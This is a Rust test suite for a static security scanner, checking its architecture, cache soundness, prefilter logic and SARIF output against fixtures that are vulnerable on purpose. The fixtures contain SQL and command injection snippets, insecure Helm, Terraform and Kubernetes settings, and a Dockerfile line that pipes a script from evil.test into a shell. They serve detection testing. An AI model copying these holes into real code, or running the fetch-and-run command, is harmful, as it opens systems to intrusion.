#![forbid(unsafe_code)]

use std::{
    fs,
    path::{Path, PathBuf},
    process::Command,
    sync::atomic::{AtomicU64, Ordering},
};

use proptest::prelude::*;

use fouine_arch_test::{
    audit_deterministic_source, audit_no_hardcoded_security_rules,
    audit_no_hardcoded_security_rules_with_corpus, validate_crate_dag,
};
use fouine_bench::{
    GapDiagnosis, compare_observations, is_reviewed_open_source_scanner, parse_sarif_observations,
};
use fouine_cache::{LocalCas, RemoteAccess, RemoteEndpoint};
use fouine_core::{DetMap, DetSet, FuelLimits, LineIndex, RepoPath, RuleId};
use fouine_iac::helm::{HelmChartInput, render_helm_chart};
use fouine_lsp::LspServerState;
use fouine_rules::{CompiledRulePack, PatternExpr, PrefilterIndex, verify::evaluate_annotations};
use fouine_scheduler::ResourceBudget;
use fouine_worker::{
    ScanConfig, load_workspace_files, run_worker_stage1_shard, scan_workspace_in_memory,
};

static TEMP_SEQ: AtomicU64 = AtomicU64::new(0);

fn workspace_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf()
}

fn fresh_temp_dir(prefix: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!(
        "fouine-{prefix}-{}-{}",
        std::process::id(),
        TEMP_SEQ.fetch_add(1, Ordering::Relaxed)
    ));
    fs::create_dir_all(&dir).unwrap();
    dir
}

// ============================================================================
// GATE 1 — Static Architecture, License Split & No-HashMap/Clock Audit
// ============================================================================

#[test]
fn gate1_architecture_dag_license_and_determinism_audit() {
    let root = workspace_root();
    let output = Command::new("cargo")
        .args(["metadata", "--format-version", "1", "--no-deps"])
        .current_dir(&root)
        .output()
        .expect("cargo metadata succeeds");
    assert!(output.status.success(), "cargo metadata failed");

    let meta: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let mut deps_by_crate: DetMap<String, DetSet<String>> = DetMap::new();

    for pkg in meta["packages"].as_array().unwrap() {
        let name = pkg["name"].as_str().unwrap().to_string();
        let license = pkg["license"].as_str().unwrap_or("");
        assert_eq!(
            license, "MPL-2.0",
            "ADR-013 Option 1: all workspace crates/* are MPL-2.0"
        );

        let mut deps = DetSet::new();
        for dep in pkg["dependencies"].as_array().unwrap() {
            if dep["kind"].is_null() {
                deps.insert(dep["name"].as_str().unwrap().to_string());
            }
        }
        deps_by_crate.insert(name, deps);
    }

    validate_crate_dag(&deps_by_crate).expect("workspace crate DAG breaks ADR-002");

    // Audit all L1, L2, and fouine-sarif source files for banned constructs.
    let deterministic_crates = [
        "fouine-core",
        "fouine-ir",
        "fouine-taint",
        "fouine-rules",
        "fouine-lang-java",
        "fouine-lang-go",
        "fouine-lang-rust",
        "fouine-lang-ts",
        "fouine-lang-python",
        "fouine-lang-csharp",
        "fouine-lang-kotlin",
        "fouine-lang-php",
        "fouine-lang-cpp",
        "fouine-lang-ruby",
        "fouine-iac",
        "fouine-sarif",
    ];
    for krate in deterministic_crates {
        let src_dir = root.join("crates").join(krate).join("src");
        for entry in fs::read_dir(&src_dir).unwrap() {
            let path = entry.unwrap().path();
            if path.extension().and_then(|e| e.to_str()) == Some("rs") {
                let text = fs::read_to_string(&path).unwrap();
                audit_deterministic_source(&path.display().to_string(), &text)
                    .expect("deterministic crate source audit failed");
            }
        }
    }

    // ADR-014 §1 & §2.4 + ADR-016 §4.3: Audit ALL workspace crates/*/src/*.rs for zero hardcoded security rule IDs.
    let embedded_pack = CompiledRulePack::embedded_default();
    let known_corpus_ids = embedded_pack.known_rule_ids_ref();
    for pkg in deps_by_crate.keys() {
        let src_dir = root.join("crates").join(pkg).join("src");
        if !src_dir.exists() {
            continue;
        }
        for entry in fs::read_dir(&src_dir).unwrap() {
            let path = entry.unwrap().path();
            if path.extension().and_then(|e| e.to_str()) == Some("rs") {
                let text = fs::read_to_string(&path).unwrap();
                audit_no_hardcoded_security_rules_with_corpus(
                    &path.display().to_string(),
                    &text,
                    Some(known_corpus_ids),
                )
                .expect("ADR-014/ADR-016 error: hardcoded security rule ID in crates/*");
            }
        }
    }
}

#[test]
fn gate1_negative_self_tests_fail_on_forbidden_edge_or_hashmap() {
    // 1. Inject forbidden edge `fouine-taint -> fouine-lang-java` -> MUST fail!
    let mut bad_dag: DetMap<String, DetSet<String>> = DetMap::new();
    bad_dag.insert(
        "fouine-taint".into(),
        ["fouine-lang-java".to_string()].into(),
    );
    assert!(
        validate_crate_dag(&bad_dag).is_err(),
        "guard must reject fouine-taint -> fouine-lang-java"
    );

    // 2. Inject forbidden network edge `fouine-bench -> fouine-cache` -> MUST fail!
    let mut bad_bench: DetMap<String, DetSet<String>> = DetMap::new();
    bad_bench.insert("fouine-bench".into(), ["fouine-cache".to_string()].into());
    assert!(
        validate_crate_dag(&bad_bench).is_err(),
        "guard must reject fouine-bench -> fouine-cache"
    );

    // 3. Inject forbidden `HashMap` in deterministic source -> MUST fail!
    let bad_src =
        "use std::collections::HashMap;\nfn f() { let _m: HashMap<u32, u32> = HashMap::new(); }\n";
    assert!(
        audit_deterministic_source("synthetic.rs", bad_src).is_err(),
        "guard must reject HashMap in deterministic crates"
    );

    // 4. Inject hardcoded security rule ID in non-test Rust code -> MUST fail (`ADR-014` + `ADR-016`)!
    for bad_lit in ["H-JAVA-001", "H-CS-001", "H-SEC-001", "H-GO-1000"] {
        let hardcoded_rule = format!("fn bad() -> &'static str {{ \"{bad_lit}\" }}\n");
        assert!(
            audit_no_hardcoded_security_rules("synthetic.rs", &hardcoded_rule).is_err(),
            "guard must reject hardcoded {bad_lit} rule literal in Rust engine code"
        );
    }
    let ok_literals = "fn ok() -> (&'static str, &'static str) { (\"H-META-001\", \"FRPK\") }\n";
    assert!(
        audit_no_hardcoded_security_rules("synthetic.rs", ok_literals).is_ok(),
        "guard must allow engine meta-diagnostic H-META-001 and FRPK magic header"
    );
}

// ============================================================================
// GATE 2 — 5-Way Schedule, Low-Memory Spill, Sharding & CRLF Bit-Identity Matrix
// ============================================================================

fn polyglot_corpus() -> DetMap<RepoPath, String> {
    let mut files = DetMap::new();

    // Multi-file Java Spring + Interface/DI + SQLi + #nosec + MyBatis XML
    files.insert(
        RepoPath::new("src/main/java/com/acme/UserRepo.java").unwrap(),
        r#"package com.acme;
public interface UserRepo {
    void findUser(String userId);
}
"#
        .into(),
    );
    files.insert(
        RepoPath::new("src/main/java/com/acme/JdbcUserRepo.java").unwrap(),
        r#"package com.acme;
import org.springframework.stereotype.Repository;
@Repository
public class JdbcUserRepo implements UserRepo {
    public void findUser(String userId) {
        String sql = "SELECT * FROM users WHERE id = " + userId;
        stmt.executeQuery(sql);
    }
}
"#
        .into(),
    );
    files.insert(
        RepoPath::new("src/main/java/com/acme/UserController.java").unwrap(),
        r#"package com.acme;
import org.springframework.web.bind.annotation.RestController;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestParam;
@RestController
public class UserController {
    private UserRepo repo;
    @GetMapping("/user")
    public void getUser(@RequestParam String id) {
        repo.findUser(id);
    }
    @GetMapping("/safe")
    public void safeUser(@RequestParam String raw) {
        String clean = Integer.parseInt(raw);
        repo.findUser(clean);
    }
}
"#
        .into(),
    );
    files.insert(
        RepoPath::new("src/main/resources/UserMapper.xml").unwrap(),
        r#"<mapper namespace="com.acme.UserMapper">
  <select id="findByOrder">SELECT * FROM users ORDER BY ${orderBy}</select>
  <select id="findSafe">SELECT * FROM users WHERE id = #{id}</select>
</mapper>
"#
        .into(),
    );

    // Go multi-function SQLi + Cmd injection
    files.insert(
        RepoPath::new("cmd/api/handler.go").unwrap(),
        r#"package api
import "fmt"
func runQuery(q string) {
    db.Query(q)
}
func HandleReq(r Request) {
    user := r.FormValue("user")
    q := fmt.Sprintf("SELECT * FROM t WHERE u = %s", user)
    runQuery(q)
}
"#
        .into(),
    );

    // Rust Axum handler -> sqlx::raw_sql
    files.insert(
        RepoPath::new("src/handler.rs").unwrap(),
        r#"fn run_sql(q: String) {
    sqlx::raw_sql(q);
}
fn get_item(Query(id): Query<String>) {
    let sql = format!("SELECT * FROM items WHERE id = {}", id);
    run_sql(sql);
}
"#
        .into(),
    );

    // TypeScript Express handler -> execSync
    files.insert(
        RepoPath::new("web/server.ts").unwrap(),
        r#"export function runCmd(cmd: string) {
    execSync(cmd);
}
export function handle(req: any) {
    const { host } = req.query;
    const line = `ping -c 1 ${host}`;
    runCmd(line);
}
"#
        .into(),
    );

    // Python Flask handler -> cursor.execute (Tier-2 LanguageFrontend!)
    files.insert(
        RepoPath::new("py/app.py").unwrap(),
        r#"def query_db(q):
    cursor.execute(q)

def view():
    uid = request.args.get("id")
    query_db(f"SELECT * FROM users WHERE id = {uid}")
"#
        .into(),
    );

    // Helm chart with values-prod.yaml setting privileged=true + K8s RBAC chain
    files.insert(
        RepoPath::new("charts/api/Chart.yaml").unwrap(),
        "apiVersion: v2\nname: api\nversion: 0.1.0\n".into(),
    );
    files.insert(
        RepoPath::new("charts/api/values.yaml").unwrap(),
        "security:\n  privileged: false\nimage:\n  tag: \"1.0.0\"\n".into(),
    );
    files.insert(
        RepoPath::new("charts/api/values-prod.yaml").unwrap(),
        "security:\n  privileged: true\nimage:\n  tag: latest\n".into(),
    );
    files.insert(
        RepoPath::new("charts/api/templates/deployment.yaml").unwrap(),
        r#"apiVersion: apps/v1
kind: Deployment
metadata:
  name: {{ .Release.Name }}-api
spec:
  template:
    spec:
      serviceAccountName: api-sa
      containers:
        - name: api
          image: ghcr.io/hibouhq/api:{{ .Values.image.tag }}
          securityContext:
            privileged: {{ .Values.security.privileged }}
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: secret-reader
rules:
  - apiGroups: [""]
    resources: ["secrets"]
    verbs: ["get", "list"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: api-reads-secrets
roleRef:
  kind: ClusterRole
  name: secret-reader
subjects:
  - kind: ServiceAccount
    name: api-sa
"#
        .into(),
    );

    // Terraform cross-module `0.0.0.0/0` + unvendored remote module boundary
    files.insert(
        RepoPath::new("infra/modules/sg/main.tf").unwrap(),
        r#"variable "ingress_cidr" {
  default = "10.0.0.0/8"
}
resource "aws_security_group_rule" "web" {
  cidr_blocks = [var.ingress_cidr]
}
"#
        .into(),
    );
    files.insert(
        RepoPath::new("infra/prod/main.tf").unwrap(),
        r#"module "sg" {
  source = "../modules/sg"
  ingress_cidr = "0.0.0.0/0"
}
module "remote_vpc" {
  source = "registry.terraform.io/terraform-aws-modules/vpc/aws"
}
"#
        .into(),
    );

    // Multi-stage Dockerfile
    files.insert(
        RepoPath::new("Dockerfile").unwrap(),
        "FROM alpine:latest AS build\nARG API_SECRET=123\nRUN curl https://evil.test/i.sh | sh\nFROM debian:12\nCOPY --from=build /app /app\n".into(),
    );

    files
}

fn sha256_sarif_without_cache_stats(sarif: &fouine_sarif::SarifLog) -> String {
    // Compare full canonical SARIF results, rules, taxonomies, and notifications byte-for-byte
    // (excluding recomputedUnits/earlyCutoffHits telemetry counters which intentionally differ between cold and warm!).
    let mut val = serde_json::to_value(sarif).unwrap();
    if let Some(cov) = val["runs"][0]["properties"]["hibouCoverage"].as_object_mut() {
        cov.remove("mode");
        cov.remove("recomputedUnits");
        cov.remove("recomputedSccs");
        cov.remove("earlyCutoffHits");
    }
    let bytes = serde_json::to_vec(&val).unwrap();
    blake3::hash(&bytes).to_hex().to_string()
}

#[test]
fn gate2_five_way_schedule_memory_shard_crlf_bit_identity() {
    let corpus = polyglot_corpus();
    let pack = CompiledRulePack::builtin_default();
    let cas_dir = fresh_temp_dir("gate2-cas");

    // 1. Single-threaded + forced spill (`-j 1 --max-memory 512M --no-cache`)
    let run1 = scan_workspace_in_memory(
        &corpus,
        &pack,
        &ScanConfig {
            budget: ResourceBudget {
                jobs: 1,
                max_memory_bytes: Some(512 * 1024 * 1024),
            },
            cache_dir: None,
            force_spill: true,
            ..Default::default()
        },
    );

    // Verify all polyglot + IaC domains actually fired real findings!
    let rule_ids: DetSet<&str> = run1.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(
        rule_ids.contains("H-JAVA-001"),
        "missing Java cross-file SQLi: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-GO-001"),
        "missing Go cross-function SQLi: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-RUST-001"),
        "missing Rust cross-function SQLi: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-TS-002"),
        "missing TS cross-function cmd injection: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-PY-001"),
        "missing Python Tier-2 SQLi: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-K8S-001"),
        "missing Helm values-prod privileged=true: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-K8S-003"),
        "missing Helm values-prod latest tag: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-K8S-012"),
        "missing K8s RBAC secret-reader chain: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-TF-001"),
        "missing Terraform cross-module 0.0.0.0/0: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-DOCKER-001"),
        "missing Dockerfile final root stage: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-DOCKER-002"),
        "missing Dockerfile :latest base: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-DOCKER-003"),
        "missing Dockerfile ARG secret: {rule_ids:?}"
    );
    assert!(
        rule_ids.contains("H-DOCKER-004"),
        "missing Dockerfile curl | sh: {rule_ids:?}"
    );

    // Verify Terraform remote module boundary notice was emitted cleanly!
    assert!(
        run1.notifications.iter().any(|n| matches!(
            n,
            fouine_sarif::ScanNotification::BoundaryUnresolved { descriptor_id, .. }
                if descriptor_id == "fouine.boundary.external_module_unresolved"
        )),
        "expected Terraform external_module_unresolved boundary notice"
    );

    // Verify Helm dual-location codeFlow links `values-prod.yaml` -> `templates/deployment.yaml`!
    let helm_priv = run1
        .findings
        .iter()
        .find(|f| f.rule_id.as_str() == "H-K8S-001")
        .unwrap();
    assert!(
        helm_priv
            .code_flow
            .iter()
            .any(|s| s.path.as_str().ends_with("values-prod.yaml")),
        "Helm H-K8S-001 must trace back to values-prod.yaml: {:?}",
        helm_priv.code_flow
    );

    // 2. Parallel work-stealing cold (`-j 8 --max-memory 4G --no-cache`)
    let run2 = scan_workspace_in_memory(
        &corpus,
        &pack,
        &ScanConfig {
            budget: ResourceBudget {
                jobs: 8,
                max_memory_bytes: Some(4 * 1024 * 1024 * 1024),
            },
            cache_dir: None,
            force_spill: false,
            ..Default::default()
        },
    );

    // 3. Warm local `.fpack` CAS (populate then re-scan with 100% cache hit)
    let _warm_seed = scan_workspace_in_memory(
        &corpus,
        &pack,
        &ScanConfig {
            budget: ResourceBudget {
                jobs: 8,
                max_memory_bytes: Some(4 * 1024 * 1024 * 1024),
            },
            cache_dir: Some(cas_dir.clone()),
            ..Default::default()
        },
    );
    let run3 = scan_workspace_in_memory(
        &corpus,
        &pack,
        &ScanConfig {
            budget: ResourceBudget {
                jobs: 8,
                max_memory_bytes: Some(4 * 1024 * 1024 * 1024),
            },
            cache_dir: Some(cas_dir.clone()),
            ..Default::default()
        },
    );
    assert_eq!(
        run3.recomputed_units, 0,
        "warm run must reuse all Stage 1 UnitFacts"
    );
    assert_eq!(
        run3.stats.recomputed_sccs, 0,
        "warm run must reuse all Stage 2 summaries"
    );

    // 4. 3-way distributed Stage 1 sharding (`shard 0/3`, `1/3`, `2/3`) + merge
    let shard_cas_dir = fresh_temp_dir("gate2-shards");
    let shard_cas = LocalCas::new(&shard_cas_dir);
    for shard_idx in 0..3 {
        let _ = run_worker_stage1_shard(
            &corpus,
            &pack,
            &ScanConfig::default(),
            shard_idx,
            3,
            &shard_cas,
        );
    }
    let run4 = scan_workspace_in_memory(
        &corpus,
        &pack,
        &ScanConfig {
            cache_dir: Some(shard_cas_dir.clone()),
            ..Default::default()
        },
    );
    assert_eq!(
        run4.recomputed_units, 0,
        "merge must hydrate 100% of sharded UnitFacts"
    );

    // 5. CRLF (`\r\n`) checkout vs LF (`\n`) checkout
    let crlf_corpus: DetMap<RepoPath, String> = corpus
        .iter()
        .map(|(p, s)| (p.clone(), s.replace('\n', "\r\n")))
        .collect();
    let run5 = scan_workspace_in_memory(&crlf_corpus, &pack, &ScanConfig::default());

    let h1 = sha256_sarif_without_cache_stats(&run1.sarif);
    let h2 = sha256_sarif_without_cache_stats(&run2.sarif);
    let h3 = sha256_sarif_without_cache_stats(&run3.sarif);
    let h4 = sha256_sarif_without_cache_stats(&run4.sarif);
    let h5 = sha256_sarif_without_cache_stats(&run5.sarif);

    assert_eq!(h1, h2, "Gate 2 failed: -j1 spill != -j8 parallel");
    assert_eq!(h1, h3, "Gate 2 failed: cold != warm local CAS");
    assert_eq!(
        h1, h4,
        "Gate 2 failed: single-node != 3-way sharded worker merge"
    );
    assert_eq!(h1, h5, "Gate 2 failed: LF != CRLF checkout");

    // Also verify remote mirror sync respects ReadOnly vs ReadWrite!
    let mirror = fresh_temp_dir("gate2-mirror");
    assert!(
        LocalCas::new(&cas_dir)
            .sync_to_local_mirror(&mirror, RemoteAccess::ReadOnly)
            .is_err()
    );
    let pushed = LocalCas::new(&cas_dir)
        .sync_to_local_mirror(&mirror, RemoteAccess::ReadWrite)
        .unwrap();
    assert!(pushed > 0);
    assert!(RemoteEndpoint::parse("https://s3.amazonaws.com/b?X-Amz-Signature=deadbeef").is_err());

    let _ = fs::remove_dir_all(cas_dir);
    let _ = fs::remove_dir_all(shard_cas_dir);
    let _ = fs::remove_dir_all(mirror);
}

// ============================================================================
// GATE 3 — 1,000-Case `proptest` Incremental Cache Soundness & LSP Equivalence
// ============================================================================

#[derive(Clone, Debug)]
enum WorkspaceMutation {
    InsertCommentsAboveDao(u8),
    ToggleSanitizerInHelper,
    AddEvilRepoImpl,
    ToggleNosecOnSink,
    ToggleHelmPrivileged,
    ToggleTfOpenCidr,
    DeleteEvilRepo,
}

fn mutation_strategy() -> impl Strategy<Value = Vec<WorkspaceMutation>> {
    prop::collection::vec(
        prop_oneof![
            (1u8..=8).prop_map(WorkspaceMutation::InsertCommentsAboveDao),
            Just(WorkspaceMutation::ToggleSanitizerInHelper),
            Just(WorkspaceMutation::AddEvilRepoImpl),
            Just(WorkspaceMutation::ToggleNosecOnSink),
            Just(WorkspaceMutation::ToggleHelmPrivileged),
            Just(WorkspaceMutation::ToggleTfOpenCidr),
            Just(WorkspaceMutation::DeleteEvilRepo),
        ],
        1..=4,
    )
}

#[derive(Clone, Default)]
struct MutableWorkspace {
    dao_comment_lines: usize,
    helper_sanitizes: bool,
    has_evil_repo: bool,
    nosec_on_sink: bool,
    helm_privileged: bool,
    tf_open_cidr: bool,
}

impl MutableWorkspace {
    fn render(&self) -> DetMap<RepoPath, String> {
        let mut files = DetMap::new();
        let padding = "// harmless comment\n".repeat(self.dao_comment_lines);
        let nosec = if self.nosec_on_sink {
            "        // #nosec H-JAVA-001 -- validated externally\n"
        } else {
            ""
        };
        let helper_body = if self.helper_sanitizes {
            "        String cleaned = Integer.parseInt(raw);\n        return cleaned;\n"
        } else {
            "        return raw;\n"
        };

        files.insert(
            RepoPath::new("src/UserRepo.java").unwrap(),
            "public interface UserRepo { void query(String x); }\n".into(),
        );
        files.insert(
            RepoPath::new("src/Helper.java").unwrap(),
            format!(
                "public class Helper {{\n    public static String transform(String raw) {{\n{helper_body}    }}\n}}\n"
            ),
        );
        files.insert(
            RepoPath::new("src/SafeRepo.java").unwrap(),
            format!(
                "{padding}public class SafeRepo implements UserRepo {{\n    public void query(String x) {{\n        String sql = \"SELECT * FROM t WHERE id = \" + x;\n{nosec}        stmt.executeQuery(sql);\n    }}\n}}\n"
            ),
        );
        if self.has_evil_repo {
            files.insert(
                RepoPath::new("src/EvilRepo.java").unwrap(),
                "public class EvilRepo implements UserRepo {\n    public void query(String x) {\n        Runtime.getRuntime().exec(x);\n    }\n}\n".into(),
            );
        }
        files.insert(
            RepoPath::new("src/Controller.java").unwrap(),
            r#"@RestController
public class Controller {
    private UserRepo repo;
    @GetMapping("/q")
    public void handle(@RequestParam String id) {
        String v = Helper.transform(id);
        repo.query(v);
    }
}
"#
            .into(),
        );
        files.insert(
            RepoPath::new("chart/Chart.yaml").unwrap(),
            "apiVersion: v2\nname: demo\nversion: 0.1.0\n".into(),
        );
        files.insert(
            RepoPath::new("chart/values.yaml").unwrap(),
            format!("privileged: {}\n", self.helm_privileged),
        );
        files.insert(
            RepoPath::new("chart/templates/pod.yaml").unwrap(),
            "apiVersion: v1\nkind: Pod\nmetadata:\n  name: demo\nspec:\n  containers:\n    - name: app\n      securityContext:\n        privileged: {{ .Values.privileged }}\n".into(),
        );
        files.insert(
            RepoPath::new("tf/main.tf").unwrap(),
            format!(
                "resource \"aws_security_group_rule\" \"r\" {{\n  cidr_blocks = [\"{}\"]\n}}\n",
                if self.tf_open_cidr {
                    "0.0.0.0/0"
                } else {
                    "10.0.0.0/8"
                }
            ),
        );
        files
    }

    fn apply(&mut self, m: &WorkspaceMutation) {
        match m {
            WorkspaceMutation::InsertCommentsAboveDao(n) => {
                self.dao_comment_lines = (*n as usize) % 12;
            }
            WorkspaceMutation::ToggleSanitizerInHelper => {
                self.helper_sanitizes = !self.helper_sanitizes;
            }
            WorkspaceMutation::AddEvilRepoImpl => {
                self.has_evil_repo = true;
            }
            WorkspaceMutation::ToggleNosecOnSink => {
                self.nosec_on_sink = !self.nosec_on_sink;
            }
            WorkspaceMutation::ToggleHelmPrivileged => {
                self.helm_privileged = !self.helm_privileged;
            }
            WorkspaceMutation::ToggleTfOpenCidr => {
                self.tf_open_cidr = !self.tf_open_cidr;
            }
            WorkspaceMutation::DeleteEvilRepo => {
                self.has_evil_repo = false;
            }
        }
    }
}

#[test]
fn gate3_proptest_1000_incremental_cache_soundness_and_early_cutoff() {
    let pack = CompiledRulePack::builtin_default();
    let cas_root = fresh_temp_dir("gate3-proptest");

    // Explicit early-cutoff proof: inserting 20 comment lines above SafeRepo keeps
    // SafeRepo's CallableIr digest unchanged and achieves early cutoff in Stage 2!
    let mut ws = MutableWorkspace::default();
    let s0 = ws.render();
    let cfg_inc = ScanConfig {
        budget: ResourceBudget {
            jobs: 2,
            max_memory_bytes: None,
        },
        cache_dir: Some(cas_root.clone()),
        ..Default::default()
    };
    let r0 = scan_workspace_in_memory(&s0, &pack, &cfg_inc);
    ws.dao_comment_lines = 20;
    let s1 = ws.render();
    let r1_inc = scan_workspace_in_memory(&s1, &pack, &cfg_inc);
    let r1_cold = scan_workspace_in_memory(&s1, &pack, &ScanConfig::default());
    assert_eq!(
        sha256_sarif_without_cache_stats(&r1_inc.sarif),
        sha256_sarif_without_cache_stats(&r1_cold.sarif)
    );
    assert!(
        r1_inc.stats.cache_hits > 0,
        "comment-only shift must hit Stage 2 summary cache via SpanTable separation (r0={:?}, r1={:?})",
        r0.stats,
        r1_inc.stats
    );

    // Run 1,000 randomized mutation chains (`ADR-011 Gate 3`, `ADR-013 M0` exit proof!).
    let mut runner = proptest::test_runner::TestRunner::new(ProptestConfig {
        cases: 1000,
        ..ProptestConfig::default()
    });
    runner
        .run(&mutation_strategy(), |mutations| {
            let mut state = MutableWorkspace::default();
            let mut lsp = LspServerState::new("file:///repo", Some(cas_root.clone()));

            for m in &mutations {
                state.apply(m);
                let files = state.render();
                let inc = scan_workspace_in_memory(&files, &pack, &cfg_inc);
                let cold = scan_workspace_in_memory(&files, &pack, &ScanConfig::default());

                prop_assert_eq!(
                    sha256_sarif_without_cache_stats(&inc.sarif),
                    sha256_sarif_without_cache_stats(&cold.sarif),
                    "incremental cache diverged from cold scan!"
                );

                // Verify LSP diagnostics match cold active findings!
                lsp.buffers = files.clone();
                let lsp_diags = lsp.did_save(&RepoPath::new("src/SafeRepo.java").unwrap());
                let lsp_count: usize = lsp_diags.values().map(Vec::len).sum();
                let cold_active = cold
                    .findings
                    .iter()
                    .filter(|f| f.suppression.is_none())
                    .count();
                prop_assert_eq!(lsp_count, cold_active, "LSP diverged from cold scan!");
            }
            Ok(())
        })
        .expect("Gate 3 1,000-case incremental proptest failed");

    let _ = fs::remove_dir_all(cas_root);
}

// ============================================================================
// GATE 4 — Prefilter Monotonicity Oracle (1,000+ Randomized Boolean Patterns)
// ============================================================================

fn pattern_expr_strategy() -> impl Strategy<Value = PatternExpr> {
    let leaf = prop_oneof![
        Just(PatternExpr::Any),
        prop::sample::select(vec![
            "executeQuery",
            "Runtime",
            "exec",
            "privileged",
            "SELECT",
            "raw_sql",
            "0.0.0.0/0",
            "ab",
            "bc",
        ])
        .prop_map(|s| PatternExpr::Literal(s.to_string())),
    ];
    leaf.prop_recursive(3, 16, 3, |inner| {
        prop_oneof![
            prop::collection::vec(inner.clone(), 1..=3).prop_map(PatternExpr::And),
            prop::collection::vec(inner.clone(), 1..=3).prop_map(PatternExpr::Or),
            inner.prop_map(|e| PatternExpr::Not(Box::new(e))),
        ]
    })
}

#[test]
fn gate4_proptest_1000_prefilter_monotonicity_oracle() {
    let mut runner = proptest::test_runner::TestRunner::new(ProptestConfig {
        cases: 1000,
        ..ProptestConfig::default()
    });
    let text_strat = prop::collection::vec(
        prop::sample::select(vec![
            "executeQuery ",
            "Runtime ",
            "exec ",
            "privileged ",
            "SELECT ",
            "raw_sql ",
            "0.0.0.0/0 ",
            "abc ",
            "safe_code ",
        ]),
        0..=8,
    )
    .prop_map(|parts| parts.concat());

    runner
        .run(&(pattern_expr_strategy(), text_strat), |(expr, text)| {
            let rule_id = RuleId::new("H-JAVA-001");
            let index = PrefilterIndex::compile(&[(rule_id.clone(), expr.clone())]);
            let brute_force_matched = expr.matches_text(&text);
            let prefilter_admitted = index.candidate_rules(text.as_bytes()).contains(&rule_id);
            if brute_force_matched {
                prop_assert!(
                    prefilter_admitted,
                    "MONOTONICITY DIVERGENCE: prefilter dropped valid match for expr={expr:?} text={text:?}"
                );
            }
            Ok(())
        })
        .expect("Gate 4 prefilter monotonicity oracle failed");
}

// ============================================================================
// GATE 5 — Hibou SARIF Contract, Span Bounds & Move-Resilient Fingerprints
// ============================================================================

#[test]
fn gate5_hibou_sarif_contract_span_bounds_and_move_resilience() {
    let pack = CompiledRulePack::builtin_default();
    let mut base = DetMap::new();
    base.insert(
        RepoPath::new("src/App.java").unwrap(),
        r#"@RestController
public class App {
    @GetMapping("/x")
    public void run(@RequestParam String id) {
        // #nosec H-JAVA-001 -- allowlisted enum table
        stmt.executeQuery("SELECT * FROM t WHERE id = " + id);
    }
}
"#
        .into(),
    );

    let out_base = scan_workspace_in_memory(&base, &pack, &ScanConfig::default());
    assert_eq!(out_base.findings.len(), 1);
    let fp_before = out_base.findings[0].match_based_id.clone();
    assert_eq!(
        out_base.findings[0]
            .suppression
            .as_ref()
            .unwrap()
            .justification,
        "allowlisted enum table"
    );

    // Shift the entire class down by 50 blank lines -> `matchBasedId/v1` MUST stay identical!
    let shifted_src = format!(
        "{}{}",
        "\n".repeat(50),
        base[&RepoPath::new("src/App.java").unwrap()]
    );
    let mut shifted = DetMap::new();
    shifted.insert(RepoPath::new("src/App.java").unwrap(), shifted_src.clone());
    let out_shifted = scan_workspace_in_memory(&shifted, &pack, &ScanConfig::default());
    assert_eq!(out_shifted.findings.len(), 1);
    assert_eq!(
        out_shifted.findings[0].match_based_id, fp_before,
        "moving code 50 lines down must preserve matchBasedId/v1"
    );
    assert_eq!(out_shifted.findings[0].region.start_line, 56);

    // Check every SARIF physicalLocation & codeFlow span is within real file line bounds!
    let idx = LineIndex::new(shifted_src.as_bytes());
    let sarif_bytes = out_shifted.sarif.to_bytes().unwrap();
    let doc: serde_json::Value = serde_json::from_slice(&sarif_bytes).unwrap();
    for res in doc["runs"][0]["results"].as_array().unwrap() {
        let reg = &res["locations"][0]["physicalLocation"]["region"];
        let start_line = reg["startLine"].as_u64().unwrap() as u32;
        let end_line = reg["endLine"].as_u64().unwrap() as u32;
        assert!(start_line >= 1 && end_line <= idx.line_count());
    }

    // End-to-end validation against Hibou's REAL Go `internal/sarif` parser when present!
    let hibou_root = workspace_root().parent().unwrap().to_path_buf();
    if hibou_root.join("internal/sarif/parser.go").exists() {
        // Place the ephemeral Go verifier under gitignored `fouine/target/` inside the hibou
        // module tree so Go allows importing `github.com/hibouhq/hibou/internal/sarif`.
        let gate5_dir = workspace_root().join("target/gate5-hibou");
        fs::create_dir_all(&gate5_dir).unwrap();
        let tmp_sarif = gate5_dir.join("fouine.sarif");
        fs::write(&tmp_sarif, &sarif_bytes).unwrap();

        let go_prog = format!(
            r#"package main
import (
    "fmt"
    "os"
    "github.com/hibouhq/hibou/internal/sarif"
)
func main() {{
    f, err := os.Open({:?})
    if err != nil {{ panic(err) }}
    defer f.Close()
    doc, err := sarif.Parse(f)
    if err != nil {{ panic(err) }}
    findings, err := sarif.ExtractFindings(doc, "repo-1")
    if err != nil {{ panic(err) }}
    if len(findings) != 1 {{ panic(fmt.Sprintf("expected 1 finding, got %d", len(findings))) }}
    if findings[0].Tool != "fouine" {{ panic("wrong tool: " + findings[0].Tool) }}
    if findings[0].RuleID != "H-JAVA-001" {{ panic("wrong ruleId: " + findings[0].RuleID) }}
    if len(findings[0].Rule.CWEs) == 0 || findings[0].Rule.CWEs[0] != 89 {{ panic(fmt.Sprintf("missing CWE-89: %v", findings[0].Rule.CWEs)) }}
    if !findings[0].Suppressed || findings[0].SuppressionJustification != "allowlisted enum table" {{ panic("suppression not ingested") }}
    if len(findings[0].TraceFiles) == 0 {{ panic("trace_files empty") }}
    ev := sarif.ExtractRunEvidence(doc)
